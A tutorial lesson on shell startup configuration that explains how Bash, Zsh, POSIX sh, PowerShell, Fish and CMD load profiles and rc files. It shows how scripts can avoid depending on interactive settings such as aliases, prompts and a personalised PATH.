# Separating Interactive Configuration from Script Configuration

You open a terminal and run a command successfully, yet that same command fails in CI, cron, a container, or on a colleague's machine. In the terminal, `python` is in `PATH`, the `ll` alias exists, and the prompt is colorful; in the script, the executable cannot be found, the program waits for a password prompt, or a startup file prints extra text to stdout so the pipeline fails to parse JSON. Many incidents stem not from the main command itself, but from **mixing configuration meant for a human sitting at a terminal with configuration an automated program must rely on**.

This lesson belongs to the **Startup Configuration** chapter of the **OPERATING_SYSTEM_SHELL_AND_ENVIRONMENT** module. We will clarify which files a shell reads by startup mode, design the boundary between **interactive configuration** and **script configuration**, and build scripts that explicitly establish session mode, paths, environment variables, exit codes, and I/O streams. These principles apply directly to Bash, POSIX `sh`, PowerShell, Windows environments, and CI/CD.

> **Core rule:** Profiles and rc files serve the **user's interactive workflow**; scripts need an **explicit runtime contract**, verify dependencies, accept controlled input configurations, and never silently depend on aliases, prompts, `PATH`, or variables that appear only because an interactive terminal started.

## 1. Two Different Purposes for Using a Shell

An **interactive shell** serves a human typing commands through a terminal. It typically needs a readable prompt, history, completions, aliases, colors, key bindings, plugins, and messages useful only to a person.

A **shell running a script** serves repeatable program execution. It typically needs deterministic paths, explicit dependencies, standardized inputs, error reporting, and output safe for another application to consume.

| Criterion | Interactive session | Scripts and automation |
| --- | --- | --- |
| Output consumer | Human operator | CI, another program, log collector |
| Prompt | Helpful | Usually unnecessary |
| Aliases/shortcuts/completions | Useful for typing faster | Should not be a dependency |
| History and theme | User preference | Not part of business logic |
| `PATH` | Can be personalized | Must be verified and controlled |
| Interactive prompts | Acceptable when a TTY exists | Must have an explicit non-interactive mode |
| Errors | Can be fixed manually | Needs exit status, stderr, cleanup, and retry policy |
| Configuration | Can depend on personal machine | Must be documented and reproducible |
| Secrets | Should not be printed in prompt/history | Use secret management; never print to logs |

**Separation does not mean zero sharing.** Some settings can apply to both environments, such as trusted tool installation paths or required locales. What matters is **intentionally deciding which layer owns them** and ensuring scripts do not implicitly depend on arbitrary user startup files.

## 2. Four Concepts Easily Confused

A shell can be described along multiple **independent** axes:

- **Interactive** vs **non-interactive**: is the shell operating under an interactive command-reading mechanism?
- **Login** vs **non-login**: was the shell initialized in login mode?
- **Has a TTY** vs **no TTY**: are input/output descriptors connected to a terminal?
- **Reads startup configuration** vs **does not**: depends on shell type, mode, options, environment, and platform.

For instance, an **interactive non-login** Bash still normally reads `~/.bashrc`. A **non-interactive login** Bash can still read login shell startup files. A script running with stdout attached to a terminal **does not automatically become an interactive shell**.

### 2.1. Distinguishing via Commands in Bash

```bash
# Bash-only: i in $- indicates interactive mode.
case $- in
  *i*) printf 'interactive=yes\n' ;;
  *)   printf 'interactive=no\n' ;;
esac

# Bash: reports whether the shell is a login shell.
if shopt -q login_shell; then
  printf 'login_shell=yes\n'
else
  printf 'login_shell=no\n'
fi

# TTY is a SEPARATE check.
if [ -t 0 ]; then printf 'stdin_tty=yes\n'; fi
if [ -t 1 ]; then printf 'stdout_tty=yes\n'; fi
```

`$-` holds active shell options; checking `*i*` is common in Bash. `shopt -q login_shell` is **Bash-specific**, not part of general POSIX `sh`. `[ -t 0 ]` or `[ -t 1 ]` tests descriptors only and does not determine whether the shell is login or whether dotfiles should be read.

### 2.2. Why `test -t` Alone Is Not Enough

An automation tool can run `bash -i` with stdin piped—interactive mode, yet no TTY. Conversely, a script `bash ./build.sh` can be run from a terminal with stdout as a TTY while still being a **non-interactive script**.

When **preventing interactive-only features from running in an rc file**, rely on the shell's own interactive criterion rather than guessing from terminal colors or an incidental environment variable.

## 3. How Does Bash Select Startup Files?

Bash has several initialization branches depending on how it is invoked. This table describes **ordinary Bash behavior**; command-line flags, environment, invocation under the name `sh`, and special modes can alter it.

| Bash startup type | Files typically read | Things to remember |
| --- | --- | --- |
| Interactive **login** | `/etc/profile`, then **the first existing and readable file** among `~/.bash_profile`, `~/.bash_login`, `~/.profile` | Does not automatically read `~/.bashrc` unless the profile explicitly sources it |
| Interactive **non-login** | `~/.bashrc`; the system may have additional config | Usually where prompt/aliases/completions belong |
| Non-interactive **non-login** | Does not automatically read `~/.bashrc`; Bash may read the file pointed to by `BASH_ENV` | Do not design scripts depending on personal rc files |
| Non-interactive **login** | Login shell startup mechanism plus rules per mode | Can occur with the `--login` option |
| When login Bash exits | Usually reads `~/.bash_logout` if applicable | Login session cleanup, not script configuration |
| Bash invoked as `sh` | Has its own compatibility/POSIX branch | Do not use the default Bash matrix to assert behavior for every `/bin/sh` |

Paths under `~` are examples in the current user's `HOME`. On distributions, system-wide files like `/etc/bash.bashrc` may also be loaded per distro setup; **this is not a portable rule across all machines**.

### 3.1. Typical Diagram

```text
                          Bash is launched
                                 |
                   +-------------+-------------+
                   |                           |
              interactive?                    no
                   |                           |
             +-----+-----+           +---------+---------+
             |           |           |                   |
           login     non-login     login             non-login
             |           |           |                   |
    /etc/profile and  ~/.bashrc   login startup      BASH_ENV if set
     one login file                 rules            and applicable
             |           |           |                   |
      user types commands / prompt   automation must manage
                                      dependencies explicitly
```

This is a **simplified diagram**, not covering Bash running in restricted mode, effective UID/GID differing from real UID/GID, special remote shells, or Bash invoked under the name `sh`.

### 3.2. Order of Login Files Is Not "Read All Three"

Login Bash normally inspects in order:

1. `~/.bash_profile`
2. `~/.bash_login`
3. `~/.profile`

and picks **the first eligible file**, rather than merging all three. Someone editing `~/.profile` may wonder why it has no effect when `~/.bash_profile` already exists and takes precedence.

### 3.3. Do Not Guess the Right File from the Terminal App Name

A terminal emulator can configure its shell as login or non-login depending on platform and profile. SSH logins, macOS Terminal, a Linux desktop tab, VS Code integrated terminal, and container terminals **do not share a mandatory universal rule**.

Do not edit `~/.profile`, `~/.bash_profile`, and `~/.bashrc` all at once just to make an alias work; **determine the actual shell and launch mode** first.

## 4. Appropriate Place for Interactive Configuration

In Bash on many systems, `~/.bashrc` holds settings for **interactive non-login sessions**, and is often sourced from a profile if login sessions should share the same UI.

Usually appropriate contents:

- `PS1`, `PROMPT_COMMAND`, prompt colors, and themes;
- Aliases for shorter typing;
- Completions for installed tools;
- Keybindings/history for interactive shells;
- Developer plugins and Git/context display logic;
- User prompts and info useful only on screen.

Contents that **usually should not sit where every script loads them**:

- `read -p` commands waiting for user input;
- `select`/interactive menus;
- `clear` and printing banners to stdout;
- Network commands without timeouts or auto-updaters;
- `cd` statements changing the caller's working directory;
- Unexpected changes to `set -euo pipefail` or `shopt`;
- `exit` causing a script-calling shell to close abruptly;
- Downloading and executing unverified files.

### 4.1. Interactive Guard at the Top of `~/.bashrc`

A simple Bash pattern:

```bash
# Configure UI only for interactive Bash.
case $- in
  *i*) ;;
  *) return ;;
esac

# Commands below are strictly for interactive Bash sessions.
PS1='\u@\h:\w\$ '
alias ll='ls -l'
```

Top-level `return` is **valid when the file is being sourced**; thus it fits `~/.bashrc` read by Bash as a startup file. If a user runs this file directly as a regular executable script, top-level `return` can fail. This file is **meant to be sourced**, not an entrypoint.

**Note:** Many machines already have a system/user-supplied interactive guard. Do not add duplicate guards or overwrite the entire dotfile before understanding the existing layout.

### 4.2. Place the Guard Before Side Effects

```bash
# UNSUITABLE: banner already printed before checking.
printf 'Welcome to my shell\n'
case $- in *i*) ;; *) return ;; esac
```

If a tool reads `~/.bashrc` under a special non-interactive circumstance, the banner has already polluted stdout before the guard has a chance to exit.

In startup files intended for broad contexts, place the guard **before** prompts/themes, logging, network calls, and commands that can affect output.

## 5. Bash Login Profile: For Session Setup, Not All Prompt Logic

A common pattern lets `~/.bash_profile` coordinate login environment setup and, when appropriate, load interactive settings from `~/.bashrc`.

**Illustrative model** example:

```bash
# ~/.bash_profile — example for login Bash.
# Add only trusted paths with a clear contract.
if [ -d "$HOME/.local/bin" ]; then
  case ":$PATH:" in
    *":$HOME/.local/bin:"*) ;;
    *) PATH="$HOME/.local/bin:$PATH" ;;
  esac
  export PATH
fi

# Load UI only when genuinely interactive.
case $- in
  *i*)
    if [ -r "$HOME/.bashrc" ]; then
      . "$HOME/.bashrc"
    fi
    ;;
esac
```

This is **not the only pattern**; it merely illustrates separating two responsibilities:

- Setting login environment for a clear reason;
- Loading interactive UI when needed, without forcing prompts and aliases onto non-interactive scripts.

### 5.1. Adding `PATH` Only Once

Using `case ":$PATH:"` in the example matches on `PATH` **component boundaries**, preventing duplicates in many simple cases. However, it does not solve everything: empty components, filesystem-equivalent paths, symlinks, locales, Windows platforms, or policies forbidding user directories ahead of system executables.

Do not automatically prepend `.` or directories writable by others to `PATH` just to make commands "convenient to run." Critical scripts must verify the actual executable and trustworthiness of search directories.

## 6. Why Should Scripts Not `source ~/.bashrc`?

A pattern commonly seen in scripts broken in CI:

```bash
#!/usr/bin/env bash
# Not recommended:
source "$HOME/.bashrc"

mytool build
```

Scripts often do this because the author's machine only finds `mytool` after an interactive shell alters `PATH`. Yet reading `~/.bashrc` can also pull in:

- Unrelated build prompts/aliases/plugins;
- Early `return` because the script is non-interactive, causing the needed `PATH` **not to be set**;
- Altered `set`/`shopt`/`umask`/`trap`;
- Banners on stdout;
- Network requests or TTY-requiring commands;
- Personal user hooks/credentials/configs;
- Executable paths differing from the CI runner.

**The right fix is not removing the interactive guard.** Put the settings **genuinely needed by the script** into a dedicated contract/config and load them **explicitly and verified**.

### 6.1. Do Not Treat Aliases as Dependencies

```bash
# ~/.bashrc might contain:
alias deploy='mytool --project example deploy'

# Scripts SHOULD NOT rely on this alias:
# deploy
```

In non-interactive Bash, alias expansion is usually disabled by default; even when enabled, aliases are user config and follow parse-time rules. For automation, use full commands or **a function/script/module with an API** loaded explicitly.

### 6.2. Do Not Use `sudo` Just to "Get a Terminal-Like `PATH`"

When a script cannot find a program, running as root/Administrator to test can **make the problem worse** and change the environment per `sudo` policy. Determine the official `PATH`, interpreter, binary location, and dependency installation method; never elevate privileges to work around startup config differences.

## 7. Non-Interactive Scripts Do Not Automatically Receive All Terminal Settings

The following invocations can produce **different contexts**:

```bash
bash ./build.sh
bash -c 'printf "hello\n"'
bash -i
```

`bash ./build.sh` and `bash -c` usually do not read `~/.bashrc` under interactive non-login Bash rules. `bash -i` requests interactive mode, which may print prompts and emit job-control warnings when lacking a TTY. Using `bash -i -c '...'` to run an automated task just because `PATH` or an alias is missing is a **fragile workaround** coupling jobs to personal dotfiles.

### 7.1. Child Shells Inherit Exported Environment, Not Everything

```bash
LOCAL_ONLY='not-exported'
export APP_MODE='development'

bash -c '
  printf "LOCAL_ONLY=%s\n" "${LOCAL_ONLY-unset}"
  printf "APP_MODE=%s\n" "${APP_MODE-unset}"
'
```

Child Bash normally sees `APP_MODE` but not `LOCAL_ONLY`. **Environment variable inheritance** does not mean it automatically ran `~/.bashrc`. Variable names like `APP_MODE` must belong to the script contract, rather than guessing meanings from a profile.

### 7.2. Functions and Aliases Are Not Default APIs for Children

```bash
helper() { printf 'interactive helper\n'; }

bash -c 'type helper 2>/dev/null || printf "helper unavailable\n"'
```

Bash has `export -f` to pass functions via the environment in supported cases, yet that is a Bash-specific mechanism with portability and security limitations. Aliases in non-interactive Bash are also usually unexpanded by default. Use executables or **intentionally loaded** libraries rather than relying on user terminal aliases/functions.

## 8. `BASH_ENV`: Non-Interactive Bash Can Still Run Startup Code

In ordinary non-interactive mode, Bash can read the `BASH_ENV` environment variable, expand the filename, and execute that file's contents as if sourced **before running the main command**.

```bash
printf 'BASH_ENV=%s\n' "${BASH_ENV-unset}"
```

If the value points to a file containing shell commands, eligible non-interactive child Bash shells can run those commands even without reading `~/.bashrc`. Therefore, the claim "Bash scripts never load startup files" is **inaccurate**.

### 8.1. `BASH_ENV` Does Not Look Up Filenames via `PATH`

Bash uses the expanded value of `BASH_ENV` as a filename; it does not search `PATH` as when locating external programs. If an organization intentionally uses `BASH_ENV`, specify a trusted path with clear version and ownership.

### 8.2. Environment Safety

`BASH_ENV` can cause the shell to **execute unexpected code** before the script. For sensitive jobs:

- Control the source providing environment variables at the runner/service manager.
- Never pass `BASH_ENV` arbitrarily from unverified inputs.
- Never use it as a "switch to import all user configuration."
- Inspect variables capable of affecting startup/lookup of other interpreters.
- Use minimal environments when high reproducibility and isolation are required.

Do not rely on `unset BASH_ENV` inside the script as a guarantee to block all effects: if the interpreter already processed `BASH_ENV` **before the script began**, `unset` runs too late.

### 8.3. Remote Shells Have Exceptions

In some environments where Bash is launched by `sshd`/remote shell daemons, Bash has a special branch and may read `~/.bashrc` even though it is not an ordinary interactive shell; behavior depends on invocation and mode, especially if Bash is invoked as `sh`.

Hence, an interactive guard inside rc files still plays a role in keeping stdout clean for SSH command invocations. Do not rely on assumptions that **every** `ssh host command` always reads or never reads `~/.bashrc`.

## 9. Script Configuration Must Be an Explicit Contract

A reliable script must define:

1. **Interpreter** and supported versions.
2. **Executable paths** or how dependencies are located via `PATH`.
3. **CLI arguments** required and valid defaults.
4. **Environment variables** permitted to affect output.
5. **Configuration files** read, their format, and who manages them.
6. **Precedence order** among CLI, env, config file, and defaults.
7. **Error policy** when inputs are missing, invalid, or files are unreadable.
8. **Exit codes, stdout, and stderr** callers can rely on.
9. **Side effects on files and child processes**, privilege levels, and cleanup.
10. **TTY conditions**: may it prompt the user, or must it fail non-interactively?

| Source | Good use | Poor use |
| --- | --- | --- |
| `--output` | Output path per run | Hiding inside a terminal alias |
| `APP_ENV` | Select environment from valid set | Inferring real privileges solely from a label |
| `APP_CONFIG` | Point to a data config file | Sourcing a file from untrusted input |
| `APP_LOG_LEVEL` | Documented log verbosity | Printing secrets to logs |
| Managed `PATH` | Program lookup in trusted directories | Implicitly depending on `~/.bashrc` |
| `~/.bashrc` | Prompt, aliases, completions | Mandatory dependency for build/deploy |

### 9.1. Config Files Are Data, Not Shell Code by Default

```bash
# UNSUITABLE if APP_CONFIG is controlled by untrusted users:
# . "$APP_CONFIG"
```

`.` or `source` **executes the file** in the current shell. It can run programs, alter `PATH`, attach traps, or call `exit`. For JSON/TOML/YAML/INI, use a proper format parser; even for simple configs, apply escaping rules, encoding checks, and validation instead of `eval`.

### 9.2. Bash Libraries Can Be Sourced, Yet Must Be Trusted

```bash
# Only when the file is app-owned code with verified origin:
# source "$script_dir/lib/common.sh"
```

The import contract should state whether it modifies `IFS`/`PATH`/`PWD`/`set`/`shopt`/`trap`. Libraries meant only to declare functions should not make network requests or print banners when sourced.

## 10. Scripts Must Resolve Paths Independently of the Terminal's `PWD`

A script that works when you are in `~/project` yet fails from cron or CI may be misusing `./config.json`. Relative paths resolve against the **process's current working directory**, not automatically relative to the script's directory.

### 10.1. Script Path in Bash

```bash
#!/usr/bin/env bash

script_dir=$(
  CDPATH= cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd -P
) || {
  printf 'ERROR: cannot resolve script directory\n' >&2
  exit 2
}

config_file="$script_dir/config/app.json"
printf 'Config path: %s\n' "$config_file"
```

The Bash pattern above uses `BASH_SOURCE`, `dirname`, and a command-substitution subshell so it does not change the calling shell's `PWD`. It works for standard file paths yet **does not automatically resolve all symlinks**, and command substitution strips trailing newlines. If an organization uses symlinked launchers or unusual pathnames, stronger path-resolution rules are needed.

### 10.2. Do Not Alter `PWD` via Automatic `cd` in RC Files

Putting `cd ~/project` in startup makes every terminal start in one folder, yet also makes software invoking a shell in special contexts **write files to the wrong place**. Configuring working directories is the responsibility of the launcher/script or runtime parameters, not an unannounced side effect from a profile.

### 10.3. Bash Paths Differ from POSIX `sh` and PowerShell

- `BASH_SOURCE` is a Bash feature, not guaranteed in `/bin/sh`.
- `$0` in shell scripts has edge cases, especially when a script is sourced.
- PowerShell provides `$PSScriptRoot` and `$PSCommandPath` in appropriate script/module contexts; there is no need to emulate `BASH_SOURCE` with text substitution.
- Containers/CI may provide a fixed working directory via runner config; document that contract clearly.

**Rule:** The path to an application's data and the working directory a user happens to stand in are two separate pieces of information.

## 11. Managing `PATH` by Runtime, Not Terminal Preference

A script can choose one of three strategies:

| Strategy | Advantage | Limitation |
| --- | --- | --- |
| Invoke executable by absolute path | Target binary is unambiguous | Less portable across machines |
| Accept `PATH` from environment and verify tools | Flexible with CI, containers, virtualenvs | May select an unexpected executable |
| Set an approved `PATH` explicitly | Reproducible in fixed images | May miss toolchains on other platforms |

Example for a **known Linux image**:

```bash
#!/usr/bin/env bash

# Use only if matching the exact image/runner being deployed.
PATH='/usr/local/bin:/usr/bin:/bin'
export PATH

if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git is required\n' >&2
  exit 127
fi

git --version
```

Do not blindly copy that `PATH` to macOS Homebrew, Nix, WSL, MSYS, or Windows. For specialized toolchains, paths are determined by the build environment itself.

### 11.1. Verifying Which Program Is Actually Selected

```bash
command -v python
type -a python
printf 'PATH=%s\n' "$PATH"
```

`command -v` reports how the shell resolves the command; `type -a` in Bash also reveals aliases, functions, builtins, or multiple same-named executables. For critical scripts, verify version, path, and installation origin—not merely "it produced output."

### 11.2. Avoid Untrusted Paths at the Front of `PATH`

If a script runs with elevated privileges or holds access tokens, and a world-writable directory sits ahead of system executables in `PATH`, a command like `tar`/`git` can run a **spoofed program**. Separating startup configuration keeps a job's tool selection from accidentally depending on user dotfiles.

### 11.3. Virtualenv Activation Is Not a Mandatory Part of Profiles

A terminal may activate a Python virtualenv and show `(venv)`. Scripts should not rely solely on that label. Invoke the venv executable via an **explicitly passed path**, or explicitly configure `PATH` for the job per contract.

```bash
# Example when the project supplies the Python path inside venv:
# "$script_dir/.venv/bin/python" -m mypackage
```

On Windows, venv executable locations differ; this is a Unix example. Even if a prompt displays `(venv)`, still verify `command -v python` and version/interpreter at runtime.

## 12. Locale, Timezone, `umask`, and `HOME` Are Runtime Configuration

Several state variables are often mistaken for "appearing automatically" because a personal terminal/profile set them:

- `LANG`, `LC_ALL`, `LC_CTYPE`: affect locale, encoding, sorting, and character classes;
- `TZ`: affects timezone for tools honoring it;
- `umask`: affects default permissions when creating files;
- `HOME`/`XDG_CONFIG_HOME`: affect where tools search for config files;
- `TMPDIR`: affects where temporary files are created;
- `PATH`: affects executable lookup;
- `BASH_ENV`: can affect non-interactive Bash startup code.

For example, a script needing deterministic byte-order sorting can **select locale for one command**:

```bash
LC_ALL=C sort ./input.txt
```

That is intentional, yet may be unsuitable for Vietnamese/Unicode string collation. Never set `LC_ALL=C` machine-wide just because one command needs byte order.

### 12.1. File Permissions and `umask`

```bash
#!/usr/bin/env bash
umask 077
# Newly created files afterward may have stricter permissions.
```

If that file runs as a **child process**, the parent shell's `umask` stays unchanged. If the same statement is **sourced** into an active session, the caller inherits the new `umask`. Thus, standalone entrypoints and sourced libraries must have **different side-effect contracts**.

### 12.2. `HOME` Is Where Tools Look for Config, Not Always a Trusted Source

Cron, systemd, and containers may set `HOME` differently from an interactive user. A CLI tool may automatically read tokens or configs under `$HOME`, resulting in using unexpected credentials.

Explicitly declare where credentials come from and verify identity/permissions through authoritative mechanisms rather than relying on a personal profile happening to select the right account.

## 13. Do Not Let Startup UI Pollute Script Stdout

A startup file printing:

```bash
printf 'Welcome to my workspace!\n'
```

can break a protocol expecting **a single JSON object**:

```text
Welcome to my workspace!
{"status":"ok"}
```

In automation, separate:

| Channel | Appropriate content |
| --- | --- |
| stdout | Protocol data for downstream consumers |
| stderr | Controlled diagnostics or error messages |
| Exit status | Success/failure per contract |
| Prompts/banners | UI for humans at a terminal; never part of machine-readable output |

### 13.1. Clean Data and Separated Stream Logging

```bash
#!/usr/bin/env bash

printf 'INFO: demo completed\n' >&2
printf '{"status":"ok"}\n'
```

In a terminal both streams appear on screen together, yet at the descriptor level they remain distinct when redirected. Banners must never be emitted to stdout of remote shells or scripts whose callers expect JSON/CSV.

### 13.2. Avoid Checks/Init Commands Emitting Unintended Output

A script loading libraries or running activation tools might accidentally print versions, greetings, or ANSI colors. If stdout must be machine-readable, require **all setup steps** to keep stdout silent and route appropriate diagnostics to stderr.

Do not blindly redirect `2>/dev/null` on every command to "clean up" output, as you can hide genuine errors. Instead, fix the component writing to the wrong channel or handle its output per contract.

## 14. `set -euo pipefail`: A Script's Decision, Not an RC File's

In Bash, many scripts set:

```bash
set -euo pipefail
```

This is a choice **for the entrypoint itself** once its semantics are understood:

- `-e` (*errexit*) can exit the shell on certain non-zero commands, yet has many exceptions around `if`, `while`, `&&`/`||`, and pipelines;
- `-u` (*nounset*) causes references to unset variables to fail;
- `pipefail` makes pipeline status reflect failing stages per Bash rules, not just the last stage.

Never place `set -euo pipefail` unconditionally at the top of `~/.bashrc` or shared libraries. A file sourced into a caller's shell can **alter error handling for every subsequent command**, including interactive prompts and unrelated tasks.

### 14.1. Use Explicit Error Checks When Needed

```bash
if command -v git >/dev/null 2>&1; then
  printf 'git available\n'
else
  printf 'ERROR: git missing\n' >&2
  exit 127
fi
```

An `if` condition answers an explicit question rather than hoping `set -e` catches everything. To reject unset mandatory variables:

```bash
: "${APP_ENV:?APP_ENV is required}"
```

This syntax is shell parameter expansion with an error message, and **does not** validate that the set value is legal; add a `case` check too.

### 14.2. Avoid Script Effects Propagating to the Parent Shell

With an entrypoint script:

```bash
bash ./build.sh
```

changes to `set`/`umask`/`cd` inside child Bash normally do not travel back to the parent shell. If someone runs:

```bash
source ./build.sh
```

the script code runs **inside the current shell**, able to change options, variables, directory, or `exit` the whole session. Source only files with a **library contract**; never treat an entrypoint as a library casually.

## 15. PowerShell: User Profiles Differ from Script Runtime

PowerShell has **profile scripts** to configure sessions per user and host. They commonly set up prompts, aliases, PSReadLine options, personal tool imports, or terminal-oriented environment settings.

Inspect a PowerShell session's profiles:

```powershell
$PROFILE
$PROFILE.CurrentUserCurrentHost
$PROFILE.CurrentUserAllHosts
$PROFILE.AllUsersCurrentHost
$PROFILE.AllUsersAllHosts
```

Profile files **may not exist yet**. Paths typically differ among PowerShell 7, Windows PowerShell 5.1, VS Code, and other hosts; do not assume every user has the same file.

### 15.1. Running Scripts Without Loading Profiles

When `pwsh` is available:

```powershell
pwsh -NoProfile -File ./build.ps1
```

For Windows PowerShell on Windows:

```powershell
powershell.exe -NoProfile -File .\build.ps1
```

`-NoProfile` prevents the new session from reading standard profiles. It **does not erase inherited environment** from the parent process, does not guarantee module dependencies are installed, and does not turn the script into a sandbox. Libraries/modules imported by the script can still create side effects.

### 15.2. Prompts/Aliases Are Only Interactive Experience

```powershell
# Suitable content for interactive profiles:
function prompt {
    'PS ' + (Get-Location).Path + '> '
}

Set-Alias -Name g -Value Get-ChildItem
```

A build script should call `Get-ChildItem` or intentionally import module APIs instead of expecting the user's `g` alias. Defining `prompt` only governs UI, never replacing program input configuration.

### 15.3. Validated Parameters Instead of Vague Profile Variables

```powershell
# build.ps1 — illustrative interface example.
[CmdletBinding()]
param(
    [ValidateSet('dev', 'test', 'prod')]
    [string] $Environment = 'dev',

    [Parameter(Mandatory)]
    [string] $OutputDirectory
)

$ErrorActionPreference = 'Stop'

Write-Verbose ('Environment={0}' -f $Environment)
Write-Output ('OutputDirectory={0}' -f $OutputDirectory)
```

Caller:

```powershell
pwsh -NoProfile -File ./build.ps1 -Environment test -OutputDirectory ./out
```

The example only prints values and **does not create the output directory yet**. In real apps, validate permissions/paths and define error handling for native commands explicitly, without assuming `$ErrorActionPreference` catches every native exit code.

### 15.4. `$PSScriptRoot` and Working Directory

Inside an eligible PowerShell script/module file:

```powershell
$configPath = Join-Path -Path $PSScriptRoot -ChildPath 'config/app.json'
Write-Output $configPath
```

`$PSScriptRoot` locates data next to the script, distinct from `Get-Location`, which is the session's current location. In interactive consoles or code invoked in certain contexts, its value can differ/be empty. Do not assume provider paths are always filesystem paths.

### 15.5. Dot-Sourcing Modifies the Caller's Scope

```powershell
# Not equivalent:
. .\build.ps1   # Runs in current scope.
& .\build.ps1   # Invokes script in its own scope per PowerShell rules.
```

A script altering `$ErrorActionPreference`, `$env:PATH`, or `Set-Location` can affect the caller if dot-sourced. **Running a script and loading a library are two distinct contracts**, analogous to `bash script.sh` vs `source script.sh`.

## 16. POSIX `sh`: Not Just Bash Under Another Name

POSIX `sh` has `PS1`/`PS2` and an interactive startup mechanism involving `ENV` per shell rules. It **does not** mean every `sh ./script.sh` loads `~/.bashrc` or `BASH_ENV` like non-interactive Bash.

```sh
#!/bin/sh
printf 'hello from POSIX shell\n'
```

In POSIX scripts, avoid relying on `[[ ... ]]`, `source`, `BASH_SOURCE`, `shopt`, Bash arrays, or `set -o pipefail`. Use `.` when loading **trusted shell code**:

```sh
. ./lib/common.sh
```

`.` executes the file in the current shell environment. If the library alters `IFS`, `PATH`, `umask`, `PWD`, or calls `exit`, the caller is affected. POSIX `sh` does not require `local` like Bash, so manage variables inside functions carefully.

### 16.1. `ENV` Differs from `BASH_ENV`

- `BASH_ENV` belongs to **non-interactive Bash** startup where applicable.
- `ENV` usually relates to **interactive POSIX shell** startup depending on mode and implementation.
- Bash invoked under the name `sh` has its own startup branch rather than copying the full matrix of Bash invoked as `bash`.

Do not use the same file containing Bash-only syntax for both `ENV` and `BASH_ENV` if the environment may run an unsupported interpreter.

## 17. Zsh: `.zshenv` Must Stay Minimal Because It Can Affect Scripts

Zsh has multiple startup configuration layers:

| File per `HOME`/`ZDOTDIR` | Typical condition | Appropriate contents |
| --- | --- | --- |
| `.zshenv` | Many Zsh sessions, including non-interactive | Very minimal environment, no UI output |
| `.zprofile` | Login shell | Login environment setup |
| `.zshrc` | Interactive shell | Prompt, aliases, completions |
| `.zlogin` | Login shell at a later stage | Intentional login behavior |
| `.zlogout` | Login shell exiting under applicable conditions | Login session cleanup |

Ordering and system-wide files are also influenced by Zsh options, especially rc-skipping modes. `ZDOTDIR` can point startup files to a directory other than `HOME`.

### 17.1. Serious Bug When Putting Banners in `.zshenv`

```zsh
# NOT recommended in .zshenv:
# echo 'Welcome!'
# git status
# source ~/interactive-theme.zsh
```

If `.zshenv` is evaluated by non-interactive Zsh, banners and plugins can corrupt script stdout or slow down every `zsh -c` command.

### 17.2. Prompts Belong Only to Interactive Sessions

```zsh
# Illustrative content for .zshrc:
if [[ ! -o interactive ]]; then
  return
fi

PROMPT='%n@%m:%~%# '
```

The `[[ -o interactive ]]` syntax and prompt escapes above belong to Zsh; do not copy them into `/bin/sh` or CMD.

## 18. Fish and CMD Have Their Own Startup Configs

### 18.1. Fish

Fish has config files under `~/.config/fish`, including `config.fish` and `conf.d` snippets per version rules. When a file is read in non-interactive contexts as well, **guard the UI**:

```fish
if status is-interactive
    # Example only: disable default terminal greeting.
    set -g fish_greeting
end
```

Fish has different syntax and variable scopes from Bash. `status is-interactive` is not a literal equivalent of `case $-`. Fish uses the `fish_prompt` function to render prompts rather than assigning Bash's `PS1`.

### 18.2. CMD AutoRun and `/D`

On Windows, Command Prompt can be affected by Command Processor **AutoRun** (Registry) depending on configuration. The `/D` option normally skips AutoRun for a CMD session:

```bat
cmd /D /C "echo Running with AutoRun disabled"
```

It is not equivalent to `pwsh -NoProfile` and does not erase inherited environment. Do not edit the Registry just to "make your terminal match CI."

In batch files, `SETLOCAL` creates a local environment scope:

```bat
@echo off
setlocal
set "APP_ENV=test"
rem Explicit logic for this batch.
endlocal
```

`ENDLOCAL` does not undo written files or sent requests. On Windows, process/user/machine environments also have distinct scopes: ordinary build scripts should not write User/Machine environment variables just to run one job.

## 19. CI, Cron, systemd, Containers, and SSH Do Not Use the Same Profile

Automation environments differ in working directory, user, exported variables, TTY, and how interpreters are launched.

| Environment | What typically differs from personal terminal | How to design |
| --- | --- | --- |
| CI runner | Fixed checkout path, runner-supplied environment, little/no TTY | Pin runtime/toolchain, declare inputs and exit codes |
| Cron | Minimal `PATH`, cron-dependent cwd/`HOME` and environment | Specify paths, logging, and timeouts explicitly |
| systemd service | Unit defines `User`, `WorkingDirectory`, environment, and `ExecStart` | Use unit config; never rely on login profiles |
| Docker/container | Image governs filesystem and entrypoint, env passed at runtime | Pin image, declare `ENV`/`WORKDIR`/`ENTRYPOINT` |
| SSH remote command | Remote shell and startup mode depend on server/invocation, often no TTY | Control stdout, tool paths, and remote contract |
| Local terminal | User's dotfiles, aliases, history, and themes | Keep UI solely for interactive use |

### 19.1. CI: Runner Shell Is Not Necessarily the Dev Shell

A pipeline may choose `bash --noprofile --norc` or another shell; exact parameters depend on the runner. Never assume "the runner always has `~/.bashrc`." In build logs, print **non-sensitive** diagnostics such as the interpreter version and active executable path, while avoiding dumping the whole environment because secrets may leak.

Basic info example:

```bash
printf 'Bash version: %s\n' "$BASH_VERSION" >&2
command -v git >&2 || {
  printf 'ERROR: git missing\n' >&2
  exit 127
}
```

This snippet is only for Bash jobs requiring `git`. `$BASH_VERSION` is not guaranteed in POSIX `sh`.

### 19.2. Cron: Explicitly Declare `PATH` and Output Locations

Cron normally has no interactive terminal and does not automatically run login profiles as when a user opens a desktop terminal. Example representing an **illustrative crontab**:

```text
SHELL=/bin/sh
PATH=/usr/bin:/bin
15 2 * * * /opt/acme/bin/report.sh
```

Do not run or install this schedule just from reading the lesson. The `report.sh` script must determine its own config/input/output and handle errors without assuming `pwd` is the script's directory.

### 19.3. `systemd` Service: Environment Belongs to the Unit and Service Manager

A sample unit (illustrating configuration only, **not instructions to modify running services**):

```ini
[Service]
User=appuser
WorkingDirectory=/srv/app
Environment=APP_ENV=production
ExecStart=/usr/bin/python3 /srv/app/main.py
```

`ExecStart` does not mean a shell will read `appuser`'s `~/.profile` or `~/.bashrc`. If using a shell wrapper, specify the exact interpreter and options invoked.

**Note:** `systemd`'s `EnvironmentFile=` has its own parsing rules and **is not a shell script to source**. Do not mix unit data files with Bash code.

### 19.4. Containers: Image/Runtime Must Be Explicitly Defined

In a container, `WORKDIR`, `ENV`, `ENTRYPOINT`, and `CMD` determine context per configured form. An `ENTRYPOINT` using exec form does not automatically ask a shell to run login profiles. Shell form may involve a shell, yet still does not imply interactive login.

